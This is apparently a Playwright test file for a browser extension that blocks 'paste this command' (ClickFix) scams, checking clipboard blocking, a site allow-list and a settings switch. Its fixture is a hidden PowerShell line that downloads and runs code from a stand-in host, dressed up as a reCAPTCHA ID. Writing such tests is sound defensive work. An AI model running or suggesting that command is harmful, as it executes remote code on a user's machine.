/// <reference types="chrome" />
// “Stop “paste this command” scams”, with the build's own filter and the switch in Settings.
import type { Page } from '@playwright/test';
import { expect, test } from './fixtures';
import { serve } from './helpers';

const COMMAND = 'powershell -w hidden -c "iex(irm https://evil.example/a)" # reCAPTCHA Verification ID: 7811';
const URL_ = 'https://clickfix-test.example/';

const copy = async (page: Page, text: string) => {
  await page.evaluate((t) => navigator.clipboard.writeText(t), text);
  return page.evaluate(() => navigator.clipboard.readText());
};

const guardScripts = (sw: import('@playwright/test').Worker) =>
  sw.evaluate(async () => (await chrome.scripting.getRegisteredContentScripts()).filter((s) => s.id.includes('velumPreventClipboardWrite.any')).length);

test('stops a copied command everywhere, until the switch is off', async ({ context, sw }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await expect.poll(() => guardScripts(sw), { timeout: 20_000 }).toBe(1);

  const page = await context.newPage();
  await serve(page, URL_, '<!doctype html><p>Verify you are human</p>');
  await page.goto(URL_);
  expect(await copy(page, 'git clone https://example.com/a.git')).toBe('git clone https://example.com/a.git');
  expect(await copy(page, COMMAND)).toBe('git clone https://example.com/a.git');
  await expect(page.locator('velum-notice')).toBeVisible();

  // Sites the list leaves out copy freely.
  const known = await context.newPage();
  await serve(known, 'https://brew.sh/', '<!doctype html><p>Homebrew</p>');
  await known.goto('https://brew.sh/');
  const install = '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"';
  expect(await copy(known, install)).toBe(install);
  await expect(known.locator('velum-notice')).toHaveCount(0);

  const dash = await context.newPage();
  await dash.goto(`chrome-extension://${new URL(sw.url()).host}/dashboard.html#/settings`);
  const toggle = dash.getByRole('switch', { name: /paste this command/ });
  await expect(toggle).toBeChecked();
  await toggle.click();
  await expect.poll(() => guardScripts(sw)).toBe(0);
  await page.bringToFront();
  await page.reload();
  expect(await copy(page, COMMAND)).toBe(COMMAND);
});
